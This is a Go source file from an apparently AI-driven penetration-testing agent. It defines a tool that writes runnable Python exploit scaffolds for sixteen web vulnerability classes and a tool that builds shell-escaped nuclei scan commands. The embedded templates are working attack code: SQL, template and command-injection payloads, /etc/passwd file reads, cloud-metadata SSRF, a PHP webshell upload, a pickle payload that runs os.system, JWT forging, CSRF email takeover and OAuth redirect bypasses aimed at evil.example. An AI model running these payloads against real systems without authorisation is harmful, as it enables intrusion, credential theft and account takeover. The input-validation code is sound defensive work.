package agent

// P5-1e：poc_scaffold（PoC 骨架生成）+ scan_with_nuclei（确定性扫描命令）。
//
// poc_scaffold：按漏洞类别（sqli/ssti/lfi/ssrf/idor/jwt/upload/cmdi/race）生成可运行
// 的 Python 验证骨架——基线对照/载荷表/命中判据/多身份模板写好落盘到任务目录，改参数
// 即可运行。消灭「验证靠模型即兴写脚本」的不可复现问题。
//
// scan_with_nuclei：把 nuclei 调用收敛成确定性组命令——target/severity 语义校验 +
// 逐参数单引号包裹（`& ; $()` 不再被 shell 解释）+ GNU timeout 总超时 + 强制带出口
// 代理。双收益：防命令注入 + 省 token（模型不必每次手写 nuclei 命令）。

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	actool "github.com/RainClv/rapier/internal/norma/tool"
)

// pocScaffoldTemplates 是各漏洞类别的 Python 验证骨架。骨架统一约定：
//   - BASE / PAYLOADS 两个常量，改参数即可运行；
//   - 命中判据写在注释里，输出统一 "HIT" / "MISS" 前缀；
//   - 支持多身份（COOKIES 字典）做「登录→越权」对照。
var pocScaffoldTemplates = map[string]string{
	"sqli": `#!/usr/bin/env python3
"""SQL 注入验证骨架：改 BASE/PAYLOADS 后运行。命中判据=响应含错误指纹或布尔差异。"""
import requests
BASE = "http://TARGET/vuln.php?id="          # 待注入端点
PAYLOADS = ["1", "1'", "1' AND '1'='1", "1' AND '1'='2", "1 OR 1=1-- -"]
# 错误指纹：数据库报错关键词，命中即 HIT
ERR = ["sql syntax", "mysql", "ORA-", "SQLSTATE", "unclosed quotation"]
COOKIES = {}                                 # 登录态（多身份对照用）
for p in PAYLOADS:
    r = requests.get(BASE + p, cookies=COOKIES, timeout=15)
    hit = any(e.lower() in r.text.lower() for e in ERR)
    print(("HIT " if hit else "MISS ") + repr(p) + " len=" + str(len(r.text)))
`,
	"ssti": `#!/usr/bin/env python3
"""SSTI 验证骨架：改 BASE 后运行。命中判据=数学表达式被求值(7*7→49)。"""
import requests
BASE = "http://TARGET/?name="              # 模板注入点
PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"]
COOKIES = {}
for p in PAYLOADS:
    r = requests.get(BASE + p, cookies=COOKIES, timeout=15)
    print(("HIT " if "49" in r.text else "MISS ") + repr(p))
`,
	"lfi": `#!/usr/bin/env python3
"""LFI 验证骨架：改 BASE 后运行。命中判据=读到敏感文件(/etc/passwd 等)。"""
import requests
BASE = "http://TARGET/view?file="          # 文件包含点
PAYLOADS = ["../../../../etc/passwd", "....//....//etc/passwd", "php://filter/convert.base64-encode/resource=index.php"]
COOKIES = {}
for p in PAYLOADS:
    r = requests.get(BASE + p, cookies=COOKIES, timeout=15)
    hit = "root:" in r.text or "daemon:" in r.text
    print(("HIT " if hit else "MISS ") + repr(p))
`,
	"ssrf": `#!/usr/bin/env python3
"""SSRF 验证骨架：改 BASE 后运行。命中判据=服务器访问了回连地址。"""
import requests
CALLBACK = "http://YOUR-LISTENER:PORT/"     # 你的回连监听(dnslog/burp collaborator)
BASE = "http://TARGET/fetch?url="          # SSRF 点
PAYLOADS = [CALLBACK, "http://169.254.169.254/latest/meta-data/", "file:///etc/passwd"]
COOKIES = {}
for p in PAYLOADS:
    try:
        r = requests.get(BASE + p, cookies=COOKIES, timeout=15)
        print("SENT " + repr(p) + " status=" + str(r.status_code))
    except Exception as e:
        print("ERR " + repr(p) + " " + str(e))
print("HIT 判定：检查回连监听是否收到请求 / 响应是否含云元数据")
`,
	"idor": `#!/usr/bin/env python3
"""IDOR 验证骨架：改 BASE 后运行。命中判据=改 id 后能读他人资源。"""
import requests
BASE = "http://TARGET/api/user/{id}/profile"
IDS = ["1", "2", "3", "100"]               # 枚举目标 id
COOKIES = {"session": "YOUR-SESSION"}      # 低权限身份
for i in IDS:
    r = requests.get(BASE.format(id=i), cookies=COOKIES, timeout=15)
    print("id=" + i + " status=" + str(r.status_code) + " len=" + str(len(r.text)))
print("HIT 判定：低权限身份能读到高权限/他人的完整数据(而非 403)")
`,
	"jwt": `#!/usr/bin/env python3
"""JWT 验证骨架：改 TOKEN 后运行。命中判据=none 算法/弱密钥被接受。"""
import base64, json, hmac, hashlib, requests
TOKEN = "PASTE-JWT-HERE"
URL = "http://TARGET/api/me"
def b64(d): return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
h, p, s = TOKEN.split(".")
# 1) none 算法
none_tok = b64(json.loads(base64.urlsafe_b64decode(h + "=="))) + "." + b64(json.loads(base64.urlsafe_b64decode(p + "=="))) + "."
# 2) 弱密钥爆破
for secret in ["secret", "password", "key", "123456"]:
    sig = hmac.new(secret.encode(), (h + "." + p).encode(), hashlib.sha256).digest()
    weak_tok = (h + "." + p + "." + base64.urlsafe_b64encode(sig).rstrip(b"=").decode())
    for t, label in [(none_tok, "none"), (weak_tok, "secret=" + secret)]:
        r = requests.get(URL, headers={"Authorization": "Bearer " + t}, timeout=15)
        print(("HIT " if r.status_code != 401 else "MISS ") + label + " status=" + str(r.status_code))
`,
	"upload": `#!/usr/bin/env python3
"""文件上传验证骨架：改 BASE 后运行。命中判据=webshell 可被访问执行。"""
import requests
BASE = "http://TARGET/upload"             # 上传端点
SHELL = "<?php echo 'PWNED'; ?>"           # 改扩展名测试绕过: .php/.phtml/.php.jpg/.htaccess
for ext in ["php", "phtml", "php.jpg", "php5"]:
    files = {"file": ("shell." + ext, SHELL, "application/octet-stream")}
    r = requests.post(BASE, files=files, timeout=15)
    print(("UPLOADED " if r.status_code == 200 else "FAIL ") + ext + " -> " + r.text[:100])
print("HIT 判定：上传后能访问到文件并执行代码")
`,
	"cmdi": `#!/usr/bin/env python3
"""命令注入验证骨架：改 BASE 后运行。命中判据=命令被拼接执行(时间盲注/回显)。"""
import requests, time
BASE = "http://TARGET/ping?host="         # 命令拼接点
# 时间盲注：sleep 5 命中
PAYLOADS = ["127.0.0.1; sleep 5", "127.0.0.1 | sleep 5", "127.0.0.1 && sleep 5", "127.0.0.1$(sleep 5)"]
COOKIES = {}
for p in PAYLOADS:
    t0 = time.time()
    r = requests.get(BASE + p, cookies=COOKIES, timeout=20)
    dt = time.time() - t0
    print(("HIT " if dt > 4 else "MISS ") + repr(p) + " elapsed=" + str(round(dt, 2)))
`,
	"race": `#!/usr/bin/env python3
"""竞态条件验证骨架：改 BASE 后运行。命中判据=并发请求下余额/库存被重复扣减。"""
import requests, threading
BASE = "http://TARGET/api/transfer"       # 需并发触发的事务端点
DATA = {"amount": "10"}
COOKIES = {"session": "YOUR-SESSION"}
results = []
def fire():
    r = requests.post(BASE, data=DATA, cookies=COOKIES, timeout=15)
    results.append(r.status_code)
threads = [threading.Thread(target=fire) for _ in range(20)]
[t.start() for t in threads]; [t.join() for t in threads]
print("status 分布:", {s: results.count(s) for s in set(results)})
print("HIT 判定：全部 200 但后端余额只扣了一次(说明未加锁)")
`,
	"xss": `#!/usr/bin/env python3
"""XSS 验证骨架：改 BASE 后运行。命中判据=payload 原样出现在响应(未转义)且上下文可执行。"""
import requests, html
BASE = "http://TARGET/?q="                 # 反射点
PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "';alert(1);//",
    "<iframe src=javascript:alert(1)>",
]
COOKIES = {}                                 # 登录态(存储型/后台输入用)
for p in PAYLOADS:
    r = requests.get(BASE + p, cookies=COOKIES, timeout=15)
    raw = p in r.text                        # 原样回显=未转义
    encoded = html.escape(p) in r.text       # 转义回显=有防护
    print(("HIT " if raw and not encoded else "MISS ") + repr(p) + " raw=" + str(raw) + " escaped=" + str(encoded))
print("HIT 判定：payload 原样进入 HTML 且处于可执行上下文(需人工确认上下文)")
`,
	"csrf": `#!/usr/bin/env python3
"""CSRF 验证骨架：改 BASE/ACTION 后运行。命中判据=无 token 或 token 可复用/可预测时状态被改变。"""
import requests, re
ACTION = "http://TARGET/change_email"       # 状态变更端点
GET_URL = "http://TARGET/settings"          # 取 token 的页面
S = requests.Session()
S.headers["Origin"] = "http://evil.example" # 跨站来源
html = S.get(GET_URL, timeout=15).text
m = re.search(r'name=["\']csrf(?:_token)?["\']\s+value=["\']([^"\']+)', html, re.I)
token = m.group(1) if m else None
body = {"email": "attacker@evil.example"}
if token: body["csrf_token"] = token
r1 = S.post(ACTION, data=body, timeout=15, allow_redirects=False)
# 跨站不带 token 再发一次(模拟第三方表单)
body2 = {"email": "attacker2@evil.example"}
r2 = S.post(ACTION, data=body2, timeout=15, allow_redirects=False,
            cookies={"session": S.cookies.get("session", "")})
print("token 存在:", bool(token))
print("跨站响应:", r1.status_code, "| 无token响应:", r2.status_code)
print("HIT 判定：无 token 也能改变状态(非 403/非校验失败)即存在 CSRF")
`,
	"cors": `#!/usr/bin/env python3
"""CORS 错误配置验证骨架：改 BASE 后运行。命中判据=任意 Origin 被回显且允许携带凭据。"""
import requests
BASE = "http://TARGET/api/userinfo"         # 需带认证的接口
COOKIES = {"session": "YOUR-SESSION"}
ORIGINS = ["https://evil.example", "null", "http://TARGET.evil.example", "https://sub.TARGET.com"]
for o in ORIGINS:
    r = requests.get(BASE, headers={"Origin": o}, cookies=COOKIES, timeout=15)
    acao = r.headers.get("Access-Control-Allow-Origin", "")
    acac = r.headers.get("Access-Control-Allow-Credentials", "")
    hit = (acao == o or acao == "*") and acac.lower() == "true"
    print(("HIT " if hit else "MISS ") + o + " -> ACAO=" + repr(acao) + "ACAC=" + repr(acac))
print("HIT 判定：任意/反射 Origin + Allow-Credentials:true 组合=可跨域读取凭据数据")
`,
	"xxe": `#!/usr/bin/env python3
"""XXE 验证骨架：改 BASE/CALLBACK 后运行。命中判据=外部实体被解析(回连或读文件)。"""
import requests
BASE = "http://TARGET/xml"                  # 接收 XML 的端点
CALLBACK = "http://YOUR-LISTENER:PORT/xxe"  # 回连监听(dnslog/interactsh)
PAYLOADS = [
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "' + CALLBACK + '">]><r>&x;</r>',
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///proc/self/environ">]><r>&x;</r>',
]
COOKIES = {}
for p in PAYLOADS:
    try:
        r = requests.post(BASE, data=p, headers={"Content-Type": "application/xml"}, cookies=COOKIES, timeout=15)
        hit = "root:" in r.text or "PATH=" in r.text
        print(("HIT " if hit else "SENT ") + repr(p[:60]) + " status=" + str(r.status_code))
    except Exception as e:
        print("ERR " + str(e))
print("HIT 判定：响应含文件内容 或 回连监听收到请求")
`,
	"graphql": `#!/usr/bin/env python3
"""GraphQL 验证骨架：改 URL 后运行。命中判据=内省开启/字段越权/批量查询滥用。"""
import requests, json
URL = "http://TARGET/graphql"               # GraphQL 端点
HEADERS = {"Content-Type": "application/json"}
COOKIES = {}
def q(query):
    return requests.post(URL, data=json.dumps({"query": query}), headers=HEADERS, cookies=COOKIES, timeout=15)
# 1) 内省是否开启
r = q("{__schema{queryType{name}}}")
intro = "__schema" in r.text or "queryType" in r.text
print(("HIT " if intro else "MISS ") + "introspection status=" + str(r.status_code))
# 2) 常见敏感字段探测
for field in ["users{id email password}", "allUsers{username role}", "me{role isAdmin}"]:
    r = q("{" + field + "}")
    print(("HIT " if r.status_code == 200 and "errors" not in r.text.lower() else "MISS ") + field)
print("HIT 判定：内省开启 或 未授权能查到敏感字段")
`,
	"deserial": `#!/usr/bin/env python3
"""反序列化验证骨架：改 BASE/COOKIE_NAME 后运行。命中判据=恶意序列化对象触发延迟/回连/报错差异。"""
import requests, time, base64, pickle, os
BASE = "http://TARGET/"                     # 目标根
COOKIE_NAME = "session"                     # 承载序列化对象的参数/cookie
CALLBACK = "http://YOUR-LISTENER:PORT/deser"
class Probe:
    def __reduce__(self):
        return (os.system, ("sleep 5",))
payload = base64.b64encode(pickle.dumps(Probe())).decode()
for param in [COOKIE_NAME, "data", "object"]:
    t0 = time.time()
    try:
        r = requests.get(BASE, cookies={param: payload}, timeout=20)
        dt = time.time() - t0
        print(("HIT " if dt > 4 else "MISS ") + param + " elapsed=" + str(round(dt, 2)) + " status=" + str(r.status_code))
    except Exception as e:
        print("ERR " + param + " " + str(e))
print("HIT 判定：某参数触发可观察延迟/回连(需确认框架语言: Java=ysoserial / PHP=phpggc / Python=pickle)")
`,
	"oauth": `#!/usr/bin/env python3
"""OAuth/OIDC 配置缺陷验证骨架：改 AUTH_URL/CLIENT_ID 后运行。命中判据=redirect_uri 绕过/PKCE 缺失/state 可预测。"""
import requests, urllib.parse, re
AUTH_URL = "http://TARGET/oauth/authorize"  # 授权端点
CLIENT_ID = "YOUR-CLIENT-ID"
CALLBACK = "http://YOUR-LISTENER:PORT/cb"   # 回连/接收 code 的地址
REDIRECTS = [
    CALLBACK,
    CALLBACK + "@evil.example",
    "http://TARGET@evil.example/cb",
    CALLBACK + "/../evil",
    "javascript:alert(1)",
]
for redir in REDIRECTS:
    params = {"client_id": CLIENT_ID, "response_type": "code",
              "redirect_uri": redir, "state": "123456", "scope": "openid profile"}
    r = requests.get(AUTH_URL, params=params, allow_redirects=False, timeout=15)
    loc = r.headers.get("Location", "")
    hit = r.status_code in (302, 303) and ("evil" in loc or "code=" in loc)
    print(("HIT " if hit else "MISS ") + repr(redir) + " -> " + str(r.status_code) + " " + loc[:80])
# PKCE / state 检查
print("HIT 判定：redirect_uri 被宽松接受 或 state 固定可预测 或 授权码无 PKCE 即可兑换")
`,
}

func (t *ToolSet) pocScaffold() actool.CoreTool {
	return writeTool("poc_scaffold",
		"按漏洞类别生成可运行的 Python 验证骨架（基线对照/载荷表/命中判据/多身份模板写好落盘到任务目录），改 TARGET 等参数即可运行。覆盖 16 类：注入类 sqli/ssti/cmdi/xxe/deserial，访问控制类 idor/csrf/cors/oauth，客户端类 xss，服务端类 ssrf/graphql/upload，文件类 lfi，令牌类 jwt，并发类 race。比模型即兴写脚本更可复现、更省 token。",
		obj(map[string]any{
			"category": str("漏洞类别：" + pocCategories()),
			"target":   str("目标 URL 或端点，可留空后手动改骨架里的 BASE"),
			"name":     str("输出文件名（可选，默认 <category>_poc.py）"),
		}, "category"),
		func(_ context.Context, in json.RawMessage) (actool.Result, error) {
			var req struct {
				Category string `json:"category"`
				Target   string `json:"target"`
				Name     string `json:"name"`
			}
			if err := json.Unmarshal(in, &req); err != nil {
				return actool.Errorf("参数解析失败：" + err.Error()), nil
			}
			cat := strings.ToLower(strings.TrimSpace(req.Category))
			tpl, ok := pocScaffoldTemplates[cat]
			if !ok {
				return actool.Errorf("未知类别 %q，支持：" + pocCategories()), nil
			}
			if t.runEnv.WorkDir == "" {
				return actool.Errorf("poc_scaffold 仅在 worker 任务内可用（未配置运行环境）"), nil
			}
			// 落盘到任务目录（非 run 目录）：PoC 是任务级产物，跨意图可复用。
			dir := t.jobDir() // 复用 jobs 根目录结构（tasks/<taskID>/），但放独立子目录 scripts
			dir = filepath.Join(filepath.Dir(dir), "scripts")
			if err := os.MkdirAll(dir, 0o700); err != nil {
				return actool.Errorf("创建脚本目录失败：" + err.Error()), nil
			}
			body := tpl
			if req.Target != "" {
				// target 会被写进 Python 源码的字符串字面量（BASE = "http://TARGET/..."），
				// 必须拒绝能逃逸引号 / 闭合语句的字符。这里不走 shell，故允许 & = ? 等
				// URL 合法字符，只挡引号、反斜杠与空白换行。
				if strings.ContainsAny(req.Target, "\"'`\\\n\r\t ") {
					return actool.Errorf("target 含引号 / 反斜杠 / 空白字符，会破坏脚本字符串字面量，已拒绝"), nil
				}
				body = strings.Replace(body, "TARGET", req.Target, 1)
			}
			// 文件名只取 basename（剥离任何路径分量，防 ../ 穿越），再过字符白名单。
			name := filepath.Base(strings.TrimSpace(req.Name))
			if name == "" || name == "." || name == ".." {
				name = cat + "_poc.py"
			}
			for _, r := range name {
				ok := r == '.' || r == '_' || r == '-' ||
					(r >= '0' && r <= '9') || (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z')
				if !ok {
					return actool.Errorf("脚本名只允许字母、数字、点、下划线与连字符"), nil
				}
			}
			if !strings.HasSuffix(name, ".py") {
				name += ".py"
			}
			fp := filepath.Join(dir, name)
			if err := os.WriteFile(fp, []byte(body), 0o600); err != nil {
				return actool.Errorf("写文件失败：" + err.Error()), nil
			}
			return jsonResult(map[string]any{
				"category": cat,
				"path":     filepath.Join("scripts", name),
				"note":     "骨架已落盘，改 BASE/PAYLOADS/COOKIES 里的参数后 `python3 " + name + "` 运行；命中判据见脚本注释",
			})
		})
}

func pocCategories() string {
	return "sqli/ssti/cmdi/xxe/deserial/idor/csrf/cors/oauth/xss/ssrf/graphql/upload/lfi/jwt/race"
}

// scan_with_nuclei：确定性组命令，防命令注入。命令固定带 -jsonl -o，
// 产物路径随返回下发，交给 nuclei_parse 解析（P7-1：输出必经解析层）。
func (t *ToolSet) scanWithNuclei() actool.CoreTool {
	return writeTool("scan_with_nuclei",
		"用 nuclei 扫描目标：确定性组命令——target/severity 语义校验 + 逐参数单引号包裹（& ; $() 等不再被 shell 解释，防命令注入）+ 超时 + 强制带出口代理 + 固定 -jsonl 落盘。比手写 nuclei 命令更安全、更省 token。扫完用 nuclei_parse 解析 output_file 拿结构化命中（别自己 grep 原始输出）。适合后台长扫描（配合 job_start）。",
		obj(map[string]any{
			"target":     str("目标 URL/IP/域名（会做合法性校验）"),
			"severity":   str("漏洞等级过滤：info/low/medium/high/critical，逗号分隔，默认 critical,high"),
			"tags":       str("nuclei 标签（如 sqli,xss,rce），逗号分隔，可选"),
			"background": str("true=经 job_start 后台跑并返回 job_id；false=同步跑（默认，受命令墙钟限制）"),
		}, "target"),
		func(_ context.Context, in json.RawMessage) (actool.Result, error) {
			var req struct {
				Target     string `json:"target"`
				Severity   string `json:"severity"`
				Tags       string `json:"tags"`
				Background string `json:"background"`
			}
			if err := json.Unmarshal(in, &req); err != nil {
				return actool.Errorf("参数解析失败：" + err.Error()), nil
			}
			target := strings.TrimSpace(req.Target)
			if target == "" {
				return actool.Errorf("target 必填"), nil
			}
			// 目标合法性校验：只允许 URL / IP / 域名形态，拒绝任何 shell 元字符。
			if strings.ContainsAny(target, ";&|$`<>() \t\n'\"\\") {
				return actool.Errorf("target 含非法字符（shell 元字符），已拒绝"), nil
			}
			if t.runEnv.WorkDir == "" {
				return actool.Errorf("scan_with_nuclei 仅在 worker 任务内可用（未配置运行环境）"), nil
			}

			sev := strings.TrimSpace(req.Severity)
			if sev == "" {
				sev = "critical,high"
			}
			// severity 白名单校验。
			allowed := map[string]bool{"info": true, "low": true, "medium": true, "high": true, "critical": true}
			for _, s := range strings.Split(sev, ",") {
				s = strings.ToLower(strings.TrimSpace(s))
				if !allowed[s] {
					return actool.Errorf("非法 severity，可选 info/low/medium/high/critical"), nil
				}
			}

			// 逐参数单引号包裹：shell 元字符不再被解释。
			sq := func(s string) string { return "'" + strings.ReplaceAll(s, "'", "'\\''") + "'" }
			cmd := "nuclei -u " + sq(target) + " -severity " + sq(sev)
			if tags := strings.TrimSpace(req.Tags); tags != "" {
				for _, tg := range strings.Split(tags, ",") {
					tg = strings.TrimSpace(tg)
					if strings.ContainsAny(tg, ";&|$`<>() \t\n'\"\\") {
						return actool.Errorf("tags 含非法字符，已拒绝"), nil
					}
				}
				cmd += " -tags " + sq(tags)
			}
			// 强制带出口代理（recording MITM），与 Bash 子进程同一通道留痕。
			if t.runEnv.Proxy != "" {
				cmd += " -proxy " + sq(t.runEnv.Proxy)
			}

			// 固定 -jsonl 落盘：扫描器输出必须能被确定性解析，否则「扫到了什么」
			// 只能靠模型转述（同一份输出换模型就是另一份清单）。目录先建好，
			// 用绝对路径——后台作业的 cmd.Dir 是 job 目录，相对路径会落错地方。
			scanDir := t.scanRoot()
			if err := os.MkdirAll(scanDir, 0o700); err != nil {
				return actool.Errorf("创建扫描产物目录失败：" + err.Error()), nil
			}
			// 文件名带微秒后缀：同一秒内两次扫描（换模板集重扫）不能互相覆盖。
			now := time.Now()
			outName := fmt.Sprintf("nuclei_%s_%06d.jsonl", now.Format("20060102T150405"), now.Nanosecond()/1000)
			outAbs := filepath.Join(scanDir, outName)
			cmd += " -jsonl -silent -o " + sq(outAbs)
			// GNU timeout 总超时 600s。
			cmd = "timeout 600 " + cmd
			outRel := filepath.Join("scans", outName)

			if strings.EqualFold(strings.TrimSpace(req.Background), "true") {
				// 后台：经 startJob 通道（跨意图存活）。
				id := newJobID()
				dir := filepath.Join(t.jobDir(), id)
				_ = os.MkdirAll(dir, 0o700)
				id, err := startJob(id, cmd, dir, t.taskID, 0, t.runEnv.Proxy, t.runEnv.CACert)
				if err != nil {
					return actool.Errorf("启动后台扫描失败：" + err.Error()), nil
				}
				return jsonResult(map[string]any{
					"job_id":      id,
					"command":     cmd,
					"output_file": outRel,
					"note":        "nuclei 已在后台启动：job_status 查进度，结束后 nuclei_parse(path=" + outRel + ") 拿结构化命中。jsonl 是边扫边写的，扫描中途也能解析出已完成部分",
				})
			}
			// 同步：返回构造好的命令，让 worker 用 Bash 执行（或提示）。
			return jsonResult(map[string]any{
				"command":     cmd,
				"output_file": outRel,
				"target":      target,
				"severity":    sev,
				"note":        "已构造确定性 nuclei 命令（参数已单引号包裹、防注入、带代理、-jsonl 落盘）。用 Bash 执行后，务必用 nuclei_parse(path=" + outRel + ") 解析成结构化命中——不要直接读 jsonl 原文自己 grep；也可设 background=true 后台跑",
			})
		})
}
